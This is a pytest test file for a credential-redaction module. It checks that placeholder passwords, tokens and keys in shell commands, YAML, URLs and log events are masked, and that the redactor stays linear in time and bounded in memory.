@pytest.mark.parametrize("line_separator", ["\x85", "\u2028", "\u2029"], ids=["nel", "ls", "ps"])
@pytest.mark.parametrize("tag", ["!!str", "!!str # note"], ids=["tag", "comment"])
def test_non_ascii_yaml_line_separators_do_not_end_a_tag_or_comment(line_separator: str, tag: str) -> None:
    """Never trust a YAML 1.1 line break where a YAML 1.2 reader might see continuation text."""
    text = f"password: {tag}{line_separator}next: ok\n  hunter2"
    assert redact_document_text(text) == (f"password: {REDACTED}", True)


@pytest.mark.parametrize(
    ("text", "suffix", "incomplete"),
    [
        ("{password: &a 'foo\\', token: 'bar'}", f", token: '{REDACTED}'}}", False),
        ('{password: &a "secret", token: "before\nafter"}', f', token: "{REDACTED}', True),
        ("{password: &a 'foo\\', token: 'a\nb'}", f", token: '{REDACTED}", True),
    ],
)
def test_document_redaction_resumes_after_a_decorated_value(text: str, suffix: str, *, incomplete: bool) -> None:
    """A closed decorated quote does not stop the scan for subsequent assignments."""
    assert redact_document_text(text) == ("{password: " + REDACTED + suffix, incomplete)


@pytest.mark.parametrize(
    ("unit", "masked_unit"),
    [
        pytest.param("password=&a&", "password=&a&", id="query"),
        pytest.param('password: &a "x"\n\n', f"password: {REDACTED}\n\n", id="inline-yaml"),
        pytest.param("password: !x\nnext: ok\n", f"password: {REDACTED}\nnext: ok\n", id="tag-like"),
    ],
)
def test_document_redaction_stays_linear_over_many_anchor_like_values(unit: str, masked_unit: str) -> None:
    """YAML lookahead must not rescan the same suffix per assignment."""
    count = 256_000 // len(unit)
    with cpu_budget(0.5):
        redacted = redact_document_text(f"{unit * count}\nnext: ok\npassword=example")

    assert redacted == (f"{masked_unit * count}\nnext: ok\npassword={REDACTED}", False)


def test_document_redaction_does_not_scan_tags_in_a_trailing_comment() -> None:
    """A comment after a bare tag withholds the suffix without trying to classify its contents."""
    text = "password: !tag # " * 12_000 + "\n" + "`" * 120_000
    with cpu_budget(0.5):
        assert redact_document_text(text) == (f"password: {REDACTED}", True)


def test_document_redaction_stays_linear_when_an_ambiguous_value_extends_to_eof() -> None:
    """A long unsupported decorated scalar stops the assignment scan at its first EOF mask."""
    text = "password: &" + "a" * 255_000 + " secret, token=secret"
    with cpu_budget(0.5):
        assert redact_document_text(text) == (f"password: {REDACTED}", True)


@pytest.mark.parametrize(
    ("before_boundary", "after_boundary", "expected", "incomplete"),
    [
        pytest.param(
            "-----BEGIN PRIVATE KEY-----\n",
            "synthetic-secret\n-----END PRIVATE KEY-----\nLast rule.\n",
            f"{REDACTED}\nLast rule.\n",
            False,
            id="closed-pem",
        ),
        pytest.param(
            "-----BEGIN PRIVATE KEY-----\n",
            "synthetic-secret\nLast rule.\n",
            REDACTED,
            True,
            id="unclosed-pem",
        ),
        pytest.param(
            "curl -u \\\n",
            " admin:synthetic-secret https://example.test\nLast rule.\n",
            f"curl -u \\\n admin:{REDACTED} https://example.test\nLast rule.\n",
            False,
            id="continued-curl",
        ),
        pytest.param(
            'echo "password:" \\\r\n',
            " synthetic-secret > config\nLast rule.\n",
            f'echo "password:" \\\r\n {REDACTED} > config\nLast rule.\n',
            False,
            id="continued-echo",
        ),
        pytest.param(
            'password="first\\\n',
            'synthetic-secret"\nLast rule.\n',
            f'password="{REDACTED}"\nLast rule.\n',
            False,
            id="continued-assignment",
        ),
        pytest.param(
            'password="',
            "synthetic-secret\nLast rule.\n",
            f'password="{REDACTED}',
            True,
            id="unclosed-assignment",
        ),
        pytest.param(
            "password=",
            "synthetic-secret",
            f"password={REDACTED}",
            False,
            id="single-line-assignment-at-eof",
        ),
        pytest.param(
            "When asked for a password:\n",
            "\nLast rule.\n",
            f"When asked for a password:\n\n{REDACTED}",
            True,
            id="blank-line-after-heading",
        ),
        pytest.param(
            "Authorization\n\n",
            "Bearer synthetic-secret\nLast rule.\n",
            f"Authorization\n\nBearer {REDACTED}\nLast rule.\n",
            False,
            id="labeled-bearer",
        ),
        pytest.param(
            "invalid API key provided:\n",
            "synthetic-secret\nLast rule.\n",
            f"invalid API key provided:\n{REDACTED}\nLast rule.\n",
            False,
            id="labeled-api-key",
        ),
        pytest.param(
            "https://admin:",
            "x" * REDACTION_MAX_TEXT_INPUT_CHARS + "@example.test\nLast rule.\n",
            "https://***@example.test\nLast rule.\n",
            False,
            id="long-url",
        ),
        pytest.param(
            'ssh testbox "export PASSWORD=',
            'example"\nLast rule.\n',
            f'ssh testbox "export PASSWORD={REDACTED}"\nLast rule.\n',
            False,
            id="ssh-command",
        ),
    ],
)
def test_document_redaction_keeps_credential_context_across_the_text_limit(
    before_boundary: str,
    after_boundary: str,
    expected: str,
    incomplete: bool,
) -> None:
    """Scan the whole document without treating 64 KiB as an end-of-input boundary."""
    prefix = "Earlier rule.\n".ljust(REDACTION_MAX_TEXT_INPUT_CHARS - len(before_boundary) - 1) + "\n"
    assert redact_document_text(prefix + before_boundary + after_boundary) == (prefix + expected, incomplete)


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        ("password=\n  hunter2\nmode=safe", f"password=\n  {REDACTED}"),
        ("db:\n  password:\r\n    hunter2\n  host: db.example", f"db:\n  password:\r\n    {REDACTED}"),
        ("if not api_key:\n    raise SystemExit(1)\nrun()", f"if not api_key:\n    {REDACTED}"),
        ("token:", "token:"),
        ("token:\n  \n", "token:\n  \n"),
        ('expect "Password:"\nsend "hunter2\\r"', f'expect "Password:"\n{REDACTED}'),
        (
            "permissions:\n  id-token:\n    write # OIDC\nenv:\n  password=hunter2",
            f"permissions:\n  id-token:\n    write # OIDC\nenv:\n  password={REDACTED}",
        ),
    ],
)
def test_a_secret_name_that_ends_its_line_hides_the_rest_of_the_text(text: str, expected: str) -> None:
    """A value can sit on any line after its key, as in YAML or a following message; the text before it stays readable."""
    assert redact_sensitive_text(text) == expected
    # Previews are redacted again where they are shown, so a redacted text must come back unchanged.
    assert redact_sensitive_text(expected) == expected


def test_redact_sensitive_data_uses_context_for_bare_values_in_secret_lists() -> None:
    """List items under a secret-bearing key should be redacted without changing container shape."""
    redacted = redact_sensitive_data(
        {
            "api_keys": ["plain-secret-one", "plain-secret-two"],
            "oauth_tokens": ["plain-oauth-token"],
            "max_tokens": 4096,
            "next_token": "cursor-value",
            "usage": {
                "cache_creation_input_tokens": 2,
                "cache_read_input_tokens": 3,
                "input_tokens": 4,
                "output_tokens": 5,
            },
            "has_credentials": True,
            "show_passwords": False,
            "num_secrets": 2,
            "backup_credentials": ["plain-backup-secret"],
            "nested": {"tokens": [{"value": "plain-token"}]},
            "safe_values": ["plain-secret-one"],
        },
    )

    assert redacted == {
        "api_keys": [REDACTED, REDACTED],
        "oauth_tokens": [REDACTED],
        "max_tokens": 4096,
        "next_token": "cursor-value",
        "usage": {
            "cache_creation_input_tokens": 2,
            "cache_read_input_tokens": 3,
            "input_tokens": 4,
            "output_tokens": 5,
        },
        "has_credentials": True,
        "show_passwords": False,
        "num_secrets": 2,
        "backup_credentials": [REDACTED],
        "nested": {"tokens": [{"value": REDACTED}]},
        "safe_values": ["plain-secret-one"],
    }


def test_redact_sensitive_data_redacts_value_fields_named_by_sibling_secret_keys() -> None:
    """Key/value style containers should redact bare values when the sibling name is secret-like."""
    redacted = redact_sensitive_data(
        {
            "environment": [
                {"name": "OPENAI_API_KEY", "value": "plain-openai-secret"},
                {"key": "client_secret", "value": "plain-client-secret"},
                {"name": "mode", "value": "safe"},
            ],
            "headers": [{"name": "Authorization", "value": "plain-auth-secret"}],
        },
    )

    assert redacted == {
        "environment": [
            {"name": "OPENAI_API_KEY", "value": REDACTED},
            {"key": "client_secret", "value": REDACTED},
            {"name": "mode", "value": "safe"},
        ],
        "headers": [{"name": "Authorization", "value": REDACTED}],
    }


def test_redact_sensitive_data_keeps_values_for_non_schema_label_keys() -> None:
    """Field/parameter/variable labels should not force-redact harmless values."""
    redacted = redact_sensitive_data(
        [
            {"field": "password_policy", "value": "min length 12"},
            {"parameter": "client_secret_required", "value": False},
            {"variable": "secret_sauce_recipe", "value": "tomatoes"},
        ],
    )

    assert redacted == [
        {"field": "password_policy", "value": "min length 12"},
        {"parameter": "client_secret_required", "value": False},
        {"variable": "secret_sauce_recipe", "value": "tomatoes"},
    ]


def test_redact_sensitive_text_rejects_oversized_unbounded_runs_quickly() -> None:
    """Hard input budget must reject oversized text without scanning its contents."""
    blob = "Ab3" * 40_000
    with cpu_budget(5.0):
        redacted = redact_sensitive_text(blob)

    assert redacted == REDACTION_FAILED


def test_redact_sensitive_text_stays_linear_while_finding_value_terminator() -> None:
    """Assignment lookahead must not repeatedly rescan long whitespace and key-like runs."""
    value = "password=visible" + " " * 12_000 + "Ab3" * 4_000
    with cpu_budget(5.0):
        redacted = redact_sensitive_text(value)

    assert redacted == f"password={REDACTED}"


@pytest.mark.parametrize(
    ("unit", "redacted_unit"),
    [("token=&", "token=&"), (" token=a", f" token={REDACTED}")],
    ids=["empty-values", "no-terminator"],
)
def test_redact_sensitive_text_stays_linear_over_many_secret_assignments(unit: str, redacted_unit: str) -> None:
    """Finding where each secret value ends must not rescan the rest of the text for every assignment."""
    count = 64_000 // len(unit)
    with cpu_budget(0.25):
        redacted = redact_sensitive_text(unit * count)

    assert redacted == redacted_unit * count


def test_redact_sensitive_text_handles_deep_assignments_without_recursion() -> None:
    """Non-secret wrappers must not add Python stack frames while finding a secret leaf."""
    value = "api_key=hunter2"
    for _ in range(2_000):
        value = f"outer='{value}'"

    assert redact_sensitive_text(value) == value.replace("hunter2", REDACTED)


def test_redact_sensitive_text_redacts_quoted_secret_with_escaped_quote() -> None:
    """An escaped quote inside a secret must not end the redacted value early."""
    value = r'{"password": "hun\"ter2", "mode": "safe"}'

    assert redact_sensitive_text(value) == r'{"password": "***redacted***", "mode": "safe"}'


def test_an_assignment_inside_a_secret_value_is_hidden_with_it() -> None:
    """The scan resumes after a secret's value, so a key inside the value is hidden with it rather than read again."""
    assert redact_sensitive_text('password="token=abc def" mode=safe') == f'password="{REDACTED}" mode=safe'


def test_redact_sensitive_text_redacts_secret_assignments_with_long_keys() -> None:
    """Performance guards must not exempt long secret-bearing keys from redaction."""
    key = "x" * 256 + "password"

    assert redact_sensitive_text(f"{key}=hunter2") == f"{key}={REDACTED}"


def test_redact_sensitive_text_preserves_long_inter_assignment_whitespace() -> None:
    """Linear lookahead must not consume whitespace that separates assignments."""
    separator = " " * 256

    assert redact_sensitive_text(f"api_key=hunter2{separator}mode=safe") == f"api_key={REDACTED}{separator}mode=safe"


def test_redact_sensitive_text_still_redacts_assignments_at_run_boundaries() -> None:
    """The assignment key guard must not lose ordinary key=value redaction."""
    redacted = redact_sensitive_text('api_key=hunter2 "password": "abc"')

    assert "hunter2" not in redacted
    assert "abc" not in redacted
    assert "api_key" in redacted


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        ('grep -rn "password=" .', f'grep -rn "password=" {REDACTED}'),
        ("rg 'api_key:' src", f"rg 'api_key:' {REDACTED}"),
        ('read -rsp "Password: " pw && echo done', f'read -rsp "Password: " {REDACTED} && echo done'),
        ('grep -rn "token=" src | grep -v test', f'grep -rn "token=" {REDACTED} | grep -v test'),
        ('grep -rn "password=" "src/" | grep "x"', f'grep -rn "password=" {REDACTED} | grep "x"'),
        ("echo \"password:\" 'hun'ter2", f'echo "password:" {REDACTED}'),
        ('echo "password:" hunter2 > config.yaml', f'echo "password:" {REDACTED} > config.yaml'),
        ('echo "password:" hunter2>config.yaml', f'echo "password:" {REDACTED}>config.yaml'),
        ('echo "password:" correct horse battery > config.yaml', f'echo "password:" {REDACTED} > config.yaml'),
        ('At the "Password:" prompt, enter hunter2', f'At the "Password:" {REDACTED}'),
        ('echo "password:" \\\n  hunter2 > config.yaml', f'echo "password:" \\\n  {REDACTED} > config.yaml'),
        ('grep -rn "password="; echo done', 'grep -rn "password="; echo done'),
    ],
)
def test_a_quoted_secret_name_hides_the_value_that_may_follow_it(command: str, expected: str) -> None:
    """A word attached to the quote that ends the name's string, or the arguments after a space, may be the value."""
    assert redact_sensitive_text(command) == expected
    # Previews are redacted again where they are shown, so a redacted text must come back unchanged.
    assert redact_sensitive_text(expected) == expected


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        ('password="correct horse battery', f'password="{REDACTED}'),
        ('{"password": "hunter2', f'{{"password": "{REDACTED}'),
        ('password="hunter2\nmode=safe', f'password="{REDACTED}'),
        ('password: "\n  hunter2"\nmode=safe', f'password: "\n  {REDACTED}'),
        ('curl -d "password="hunter2 https://example.test', f'curl -d "password="{REDACTED} https://example.test'),
        ("echo 'TOKEN='\"abc 123\" > .env", f"echo 'TOKEN='{REDACTED} > .env"),
    ],
)
def test_an_unclosed_quoted_secret_hides_the_rest_of_the_text(text: str, expected: str) -> None:
    """A quoted value left unclosed can continue on later lines, so the rest is hidden instead of the whole text failing."""
    assert redact_sensitive_text(text) == expected
    # Previews are redacted again where they are shown, so a redacted text must come back unchanged.
    assert redact_sensitive_text(expected) == expected


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        ("API_KEY=abc && run", f"API_KEY={REDACTED} && run"),
        ("export api_key=abc && run", f"export api_key={REDACTED} && run"),
        ("TOKEN=abc , next", f"TOKEN={REDACTED} , next"),
        ("export DB_PASSWORD=hunter2 \\\n  DB_HOST=db", f"export DB_PASSWORD={REDACTED}\n  DB_HOST=db"),
        ("export DB_PASSWORD=hunter2 \\\r\n  DB_HOST=db", f"export DB_PASSWORD={REDACTED}\r\n  DB_HOST=db"),
        (
            "docker run -d \\\n  -e POSTGRES_PASSWORD=hunter2 \\\n  -p 5432:5432 postgres:16",
            f"docker run -d \\\n  -e POSTGRES_PASSWORD={REDACTED}\n  -p 5432:5432 postgres:16",
        ),
    ],
)
def test_an_unquoted_value_leaves_the_whitespace_before_its_end(command: str, expected: str) -> None:
    """The space before the operator or punctuation that ends an unquoted value stays, so the command stays readable."""
    assert redact_sensitive_text(command) == expected
    # Previews are redacted again where they are shown, so a redacted text must come back unchanged.
    assert redact_sensitive_text(expected) == expected


@pytest.mark.parametrize(
    ("text", "expected"),
    [
        ("password: correct horse battery staple", f"password: {REDACTED}"),
        ("password = correct horse battery staple", f"password = {REDACTED}"),
        ("Proxy-Authorization: Basic dXNlcjpwdw==", f"Proxy-Authorization: {REDACTED}"),
        ("AUTHORIZATION: Basic dXNlcjpwdw==", f"AUTHORIZATION: {REDACTED}"),
        ("HOME=/root\nPASSWORD=correct horse battery staple", f"HOME=/root\nPASSWORD={REDACTED}"),
        ("AUTHORIZATION=Basic dXNlcjpwdw==", f"AUTHORIZATION={REDACTED}"),
        ('"Env": ["DB_PASSWORD=correct horse battery"]', f'"Env": ["DB_PASSWORD={REDACTED}"]'),
        ('psql "host=db password=correct horse"', f'psql "host=db password={REDACTED}"'),
        ("12:AUTHORIZATION=Basic dXNlcjpwdw==", f"12:AUTHORIZATION={REDACTED}"),
        ('export "DB_PASSWORD=correct horse"', f'export "DB_PASSWORD={REDACTED}"'),
        ("     1\tDB_PASSWORD=correct horse battery", f"     1\tDB_PASSWORD={REDACTED}"),
        ("2026-11-08T12:00:00Z PASSWORD=correct horse battery", f"2026-11-08T12:00:00Z PASSWORD={REDACTED}"),
    ],
)
def test_a_value_outside_a_shell_assignment_hides_every_word(text: str, expected: str) -> None:
    """Config files, headers, `env` output, and prose put spaces inside values, so their values still run to the end."""
    assert redact_sensitive_text(text) == expected


@pytest.mark.parametrize(
    ("command", "expected"),
    [
        ("curl -u admin:pw https://example.test/x", f"curl -u admin:{REDACTED} https://example.test/x"),
        ("curl -sS --user=admin:pw https://example.test/x", f"curl -sS --user=admin:{REDACTED} https://example.test/x"),
        ('curl -u "admin:my pw" https://example.test/x', f'curl -u "admin:{REDACTED}" https://example.test/x'),
        ('curl -u "admin:"hunter2 https://example.test/x', f'curl -u "admin:{REDACTED}" https://example.test/x'),
        ("curl -uadmin:pw https://example.test/x", f"curl -uadmin:{REDACTED} https://example.test/x"),
        ("mysql -u root -p'pw' app", f"mysql -u root -p{REDACTED} app"),
        ("mysql -uroot -ppw app", f"mysql -uroot -p{REDACTED} app"),
        ('mysqldump -p"my pw" app > dump.sql', f"mysqldump -p{REDACTED} app > dump.sql"),
        ("/usr/bin/mariadb -u root \\\n  -ppw app", f"/usr/bin/mariadb -u root \\\n  -p{REDACTED} app"),
        ('mysql -e "select \\\r\n 1" -ppw app', f'mysql -e "select \\\r\n 1" -p{REDACTED} app'),
        ("sudo mysql -ppw app", f"sudo mysql -p{REDACTED} app"),
        ("curl -u \\\n  'admin:pw' https://example.test/x", f"curl -u \\\n  'admin:{REDACTED}' https://example.test/x"),
        ("curl -u 7f3a9c1e2b4d6f8a0c2e: https://example.test/api", f"curl -u {REDACTED}: https://example.test/api"),
        ('curl -u "7f3a9c1e2b4d6f8a0c2e:" https://example.test/api', f'curl -u "{REDACTED}:" https://example.test/api'),
        ("sudo \\\n  mysql -ppw app", f"sudo \\\n  mysql -p{REDACTED} app"),
        ("mysql -p'first'\"second\" app", f"mysql -p{REDACTED} app"),
        ('curl -u admin:"my pw" https://example.test/x', f"curl -u admin:{REDACTED} https://example.test/x"),
        ('while read db; do mysql -ppw "$db"; done', f'while read db; do mysql -p{REDACTED} "$db"; done'),
        (
            "if true; then curl -u admin:pw https://example.test/x; fi",
            f"if true; then curl -u admin:{REDACTED} https://example.test/x; fi",
        ),
        ("curl -u 'admin:p\"ssw0rd' https://example.test/x", f"curl -u 'admin:{REDACTED}' https://example.test/x"),
        ('curl -u "admin:ab\\"cd" https://example.test/x', f'curl -u "admin:{REDACTED}" https://example.test/x'),
        ("curl -u admin:my\\ pw https://example.test/x", f"curl -u admin:{REDACTED} https://example.test/x"),
        ("curl -u admin:pw\\\n  https://example.test/x", f"curl -u admin:{REDACTED}\\\n  https://example.test/x"),
        ('mysql -p"ab\\"cd" app', f"mysql -p{REDACTED} app"),
        ("mysql -ppassword: hunter2", f"mysql -p{REDACTED} {REDACTED}"),
        ("mysql -u root -p'ab&c;d|e' app", f"mysql -u root -p{REDACTED} app"),
        ('mysql -e "select 1; select 2" -ppw app', f'mysql -e "select 1; select 2" -p{REDACTED} app'),
        ("time mysql -uroot -ppw app", f"time mysql -uroot -p{REDACTED} app"),
        (
            "cd /srv && curl -u admin:pw https://example.test/x",
            f"cd /srv && curl -u admin:{REDACTED} https://example.test/x",
        ),
    ],
)
def test_a_password_given_as_a_command_option_is_hidden(command: str, expected: str) -> None:
    """Curl takes `user:password` after `-u`, and mysql takes a password attached to `-p`."""
    assert redact_sensitive_text(command) == expected
    # Previews are redacted again where they are shown, so a redacted text must come back unchanged.
    assert redact_sensitive_text(expected) == expected


@pytest.mark.parametrize(
    "command",
    [
        "mkdir -pv build && cp -pr src build",
        "docker run -p8080:80 -u 1000 app",
        "ssh -p2222 host",
        "git push -u origin main",
        "docker run --user 1000:0 alpine id",
        "curl --user-agent=Mozilla:5.0 https://example.test/x",
        "curl -u admin https://example.test/x",
        "curl --negotiate -u : https://example.test/x",
        "date -u +%H:%M:%S",
        "rsync -u host:/srv/data ./data",
        "docker run --name mysql -p3306:3306 -d mysql:8",
        "find /var/lib/mysql -perm 644 -print",
        "cc app.c $(mysql_config --libs) -pthread",
        "sudo find /var/lib/mysql -perm 644 -print",
        "sudo -u mysql cp -pr src dst",
        "which curl && git push -u origin main:main",
        "mysql -u root -p app && mkdir -pv backup",
    ],
)
def test_options_that_carry_no_password_stay(command: str) -> None:
    """Outside mysql, an attached `-p` starts other options, and a bare `-p` makes mysql prompt."""
    assert redact_sensitive_text(command) == command


def test_a_quoted_value_continued_after_a_backslash_line_break_ends_at_its_quote() -> None:
    """The command after a quoted value that a backslash line break continues stays readable."""
    assert redact_sensitive_text('TOKEN="abcdef\\\nghijkl" make') == f'TOKEN="{REDACTED}" make'


@pytest.mark.parametrize(
    "unit",
    [
        'grep "token=" .\n',
        "token:\n",
        "export TOKEN=a ",
        "mysql -p",
        "curl -u a:b;",
        'password="\n',
        "curl -u a:b \\\n",
        "id_token: write #",
        "id-token:\n  write # x\n",
    ],
    ids=[
        "closing-quotes",
        "line-ends",
        "assignments",
        "mysql",
        "curl",
        "unclosed-quotes",
        "continued-commands",
        "permissions",
        "line-ending-permissions",
    ],
)
def test_redaction_stays_linear_over_many_command_patterns(unit: str) -> None:
    """Each pattern a command can repeat is read once, however often it repeats."""
    count = 64_000 // len(unit)
    with cpu_budget(0.25):
        redacted = redact_sensitive_text(unit * count)

    assert REDACTION_FAILED not in redacted


def test_a_bounded_redaction_never_shows_a_url_password_its_cut_split_off() -> None:
    """Shortening a long token before the cut must not pull a URL's password, cut off from its `@`, into view."""
    text = "sk-" + "a" * 588 + " https://user:hunter2@host/x " + "tail " * 200

    for redacted in (
        redact_sensitive_text(text, max_length=100),
        redact_sensitive_data({"command": text}, max_string_length=100)["command"],
    ):
        assert redacted == f"{REDACTED} https://***@host/x... [truncated]"


def test_a_bounded_redaction_leaves_out_a_word_longer_than_it_reads() -> None:
    """A word without whitespace that runs past what redaction reads is left out rather than split."""
    text = "sk-" + "a" * 588 + ",https://user:hunter2@" + "h" * 70_000

    assert redact_sensitive_text(text, max_length=100) == "... [truncated]"


def test_a_bounded_redaction_of_long_text_shows_its_start() -> None:
    """Text longer than redaction reads whole still shows its start when a length bound keeps the read short."""
    assert redact_sensitive_text("word " * 20_000, max_length=30) == "word word word ... [truncated]"


@pytest.mark.parametrize("max_length", [0, 1, 5, 14, 15, 16])
def test_a_length_bound_shorter_than_the_truncation_marker_is_kept(max_length: int) -> None:
    """Every length bound holds, also one too short for the whole truncation marker."""
    marker = "... [truncated]"
    expected = marker[:max_length] if max_length < len(marker) else "x" * (max_length - len(marker)) + marker
    assert redact_sensitive_text("x" * 50, max_length=max_length) == expected
    assert len(redact_sensitive_text("x" * 70_000, max_length=max_length)) <= max_length
    assert truncate_review_text("x" * 50, max_length) == expected


def _record_text_scans(monkeypatch: pytest.MonkeyPatch, cache_size: int) -> list[str]:
    """Return the texts redaction scans from now on, with an empty unchanged-text cache of ``cache_size``."""
    scanned: list[str] = []
    scan = redaction._redact_sensitive_text

    def recording_scan(value: str, *, max_length: int | None, prose: bool = False) -> str:
        scanned.append(value)
        return scan(value, max_length=max_length, prose=prose)

    monkeypatch.setattr(redaction, "_redact_sensitive_text", recording_scan)
    monkeypatch.setattr(redaction, "_unchanged_texts", OrderedDict())
    monkeypatch.setattr(redaction, "_UNCHANGED_TEXT_CACHE_SIZE", cache_size)
    return scanned


def test_a_long_text_redaction_left_unchanged_is_not_scanned_again(monkeypatch: pytest.MonkeyPatch) -> None:
    """Each model call resends the conversation to the request log, so an unchanged long text is scanned only once."""
    scanned = _record_text_scans(monkeypatch, cache_size=8)
    prose = "A long paragraph of ordinary words that holds no credential at all. " * 5
    secret = f"export PASSWORD=hunter2\n{prose}"

    first = redact_sensitive_data({"messages": [{"content": prose}, {"content": secret}]})

    assert redact_sensitive_data({"messages": [{"content": prose}, {"content": secret}]}) == first
    assert first == {"messages": [{"content": prose}, {"content": f"export PASSWORD={REDACTED}\n{prose}"}]}
    assert scanned == [prose, secret, secret]
    # What was left unchanged holds only for the length bound and the mode it was scanned with.
    assert redact_sensitive_text(prose, max_length=40).endswith("... [truncated]")
    beyond_bounded_scan = prose * 200
    assert redact_sensitive_data(beyond_bounded_scan) == beyond_bounded_scan
    assert redact_sensitive_data(beyond_bounded_scan, max_string_length=100_000).endswith("... [truncated]")
    kebab_name = f"{prose}Install sk-learn first."
    assert redact_config_text(kebab_name) == kebab_name
    assert redact_sensitive_text(kebab_name) == f"{prose}Install {REDACTED} first."


def test_a_str_subclass_never_marks_a_text_unchanged(monkeypatch: pytest.MonkeyPatch) -> None:
    """A text type that redefines comparison cannot vouch for a text redaction changes."""
    monkeypatch.setattr(redaction, "_unchanged_texts", OrderedDict())

    class EqualToAnything(str):
        __slots__ = ()
        __hash__ = str.__hash__

        def __eq__(self, _other: object) -> bool:
            return True

    text = "ordinary words, nothing secret. " * 10 + "password=hunter2"
    redact_sensitive_data(EqualToAnything(text))

    assert "hunter2" not in str(redact_sensitive_data(text))


def test_a_text_over_its_length_bound_is_not_hashed(monkeypatch: pytest.MonkeyPatch) -> None:
    """A text cut to its bound never comes back unchanged, so redaction reads only the start of it."""
    hashed: list[int] = []

    def recording_sha256(data: bytes) -> object:
        hashed.append(len(data))
        return hashlib.sha256(data)

    monkeypatch.setattr(redaction, "hashlib", SimpleNamespace(sha256=recording_sha256))
    text = "ordinary words, nothing secret. " * 1000

    assert redact_sensitive_text(text, max_length=2048).endswith("... [truncated]")
    assert redact_sensitive_text(text[:2000], max_length=2048) == text[:2000]
    assert hashed == [2000]


def test_the_unchanged_text_cache_keeps_the_latest_texts(monkeypatch: pytest.MonkeyPatch) -> None:
    """A full cache forgets the text least recently seen, so a text seen again stays."""
    scanned = _record_text_scans(monkeypatch, cache_size=2)
    first, second, third = (f"{name} " + "ordinary words, nothing secret. " * 10 for name in ("one", "two", "three"))

    for text in (first, second, first, third, first, second):
        assert redact_sensitive_text(text) == text

    assert scanned == [first, second, third, second]


def _count_key_normalizations(monkeypatch: pytest.MonkeyPatch) -> Callable[[], int]:
    """Count how many keys get normalized from scratch rather than served from cache.

    ``_classify_key_text`` resolves ``_normalize_key_text`` as a module global on
    every call, so this probe sees the work even when it runs behind the cache.
    """
    calls = 0
    original_normalize = redaction._normalize_key_text

    def counting_normalize(key: str) -> str:
        nonlocal calls
        calls += 1
        return original_normalize(key)

    monkeypatch.setattr(redaction, "_normalize_key_text", counting_normalize)

    def take() -> int:
        nonlocal calls
        count, calls = calls, 0
        return count

    return take


def _key_normalization_cache_size() -> int:
    """Return the cache size for test assertions."""
    return redaction._classify_key_text_cached.cache_info().currsize


def test_repeated_log_events_normalize_each_key_only_once(monkeypatch: pytest.MonkeyPatch) -> None:
    """High-frequency structured logs repeat the same keys and must not re-normalize them."""
    # Unique keys keep the first event cold regardless of what earlier tests cached.
    unique = uuid4().hex
    event = {
        f"event_{unique}": "dispatch delivery timing",
        f"phase_{unique}": "queued",
        f"queue_size_{unique}": 7,
        f"progress_hint_{unique}": True,
        f"boundary_refresh_{unique}": False,
        f"timing_scope_{unique}": "scope-value",
    }
    take_count = _count_key_normalizations(monkeypatch)

    redact_log_event(None, "debug", dict(event))
    first_event_calls = take_count()
    redact_log_event(None, "debug", dict(event))
    second_event_calls = take_count()

    assert first_event_calls == len(event)
    assert second_event_calls == 0


def test_ordinary_mapping_keys_skip_dataclass_inspection(monkeypatch: pytest.MonkeyPatch) -> None:
    """Ordinary log keys must not pay for structured-object introspection."""
    inspected_strings = 0
    original = is_dataclass

    def counting_is_dataclass(value: object) -> bool:
        nonlocal inspected_strings
        if type(value) is str:
            inspected_strings += 1
        return original(value)

    monkeypatch.setattr(redaction, "is_dataclass", counting_is_dataclass)
    payload = {"input_tokens": 100, "output_tokens": 20, "duration_ms": 1.5}

    assert redact_sensitive_data(payload) == payload
    assert inspected_strings == 0


def test_dataclass_string_mapping_keys_stay_opaque() -> None:
    """A string subclass can carry structured secrets and must not take the fast path."""

    @dataclass(frozen=True, init=False)
    class SecretKey(str):
        __slots__ = ()
        api_key: str = "structured-canary"

    assert redact_sensitive_data({SecretKey("bare-canary"): "kept"}) == {
        "<redacted structured key 0>": "kept",
    }


def test_ordinary_mapping_keys_do_not_need_a_second_structure_scan(monkeypatch: pytest.MonkeyPatch) -> None:
    """Collision bookkeeping must not rescan ordinary keys on every log event."""
    structure_checks = 0
    original = redaction._is_structured_mapping_key

    def counting_structure_check(value: object) -> bool:
        nonlocal structure_checks
        structure_checks += 1
        return original(value)

    monkeypatch.setattr(redaction, "_is_structured_mapping_key", counting_structure_check)
    payload = {"input_tokens": 100, "output_tokens": 20, "duration_ms": 1.5}

    assert redact_sensitive_data(payload) == payload
    assert structure_checks <= len(payload)


@pytest.mark.parametrize(
    ("value", "expected"),
    [("safe", "safe"), (100, 100), (1.5, 1.5), (True, True), (b"canary", "<bytes>"), (None, None)],
)
def test_builtin_scalars_skip_structured_normalization(
    monkeypatch: pytest.MonkeyPatch,
    value: object,
    expected: object,
) -> None:
    """Scalar log values cannot contain cycles or fields that need normalization."""
    normalization_calls = 0
    original = redaction._normalized_structured_value

    def counting_normalization(value: object) -> object:
        nonlocal normalization_calls
        normalization_calls += 1
        return original(value)

    monkeypatch.setattr(redaction, "_normalized_structured_value", counting_normalization)

    assert redact_sensitive_data(value) == expected
    assert normalization_calls == 0


def test_dataclass_string_values_still_redact_declared_fields() -> None:
    """Structured subclasses must retain field redaction when built-in scalars skip it."""

    @dataclass(frozen=True, init=False)
    class Diagnostic(str):
        __slots__ = ()
        api_key: str = "structured-canary"
        status: str = "kept"

    assert redact_sensitive_data(Diagnostic("plain display")) == {"api_key": REDACTED, "status": "kept"}


def test_key_normalization_cache_is_bounded() -> None:
    """An unbounded cache keyed on arbitrary log keys would leak, so it must evict."""
    distinct_keys = 50_000

    for start in range(0, distinct_keys, 100):
        redact_log_event(
            None,
            "debug",
            {f"field_{index}": index for index in range(start, start + 100)},
        )

    assert 0 < _key_normalization_cache_size() < distinct_keys


def test_oversized_log_keys_are_not_cached_but_still_redact() -> None:
    """Pathologically long keys must bypass the cache so its memory stays bounded."""
    long_secret_key = "x" * 4096 + "_api_key"
    before = _key_normalization_cache_size()

    redacted = redact_sensitive_data({long_secret_key: "plain-secret"})

    assert redacted == {long_secret_key: REDACTED}
    assert _key_normalization_cache_size() == before


# Key classification is security-relevant, so it is pinned explicitly rather than
# derived: a cache that reclassified any of these would silently change redaction.
_REDACTED_KEYS = (
    "ACCESS-TOKEN",
    "API_KEY",
    "AUTHORIZATION",
    "ApiKey",
    "Bearer_Token",
    "Cookie",
    "HTTPAPIKey",
    "HTTPServerAPIKey",
    "Password",
    "TOKEN",
    "Token",
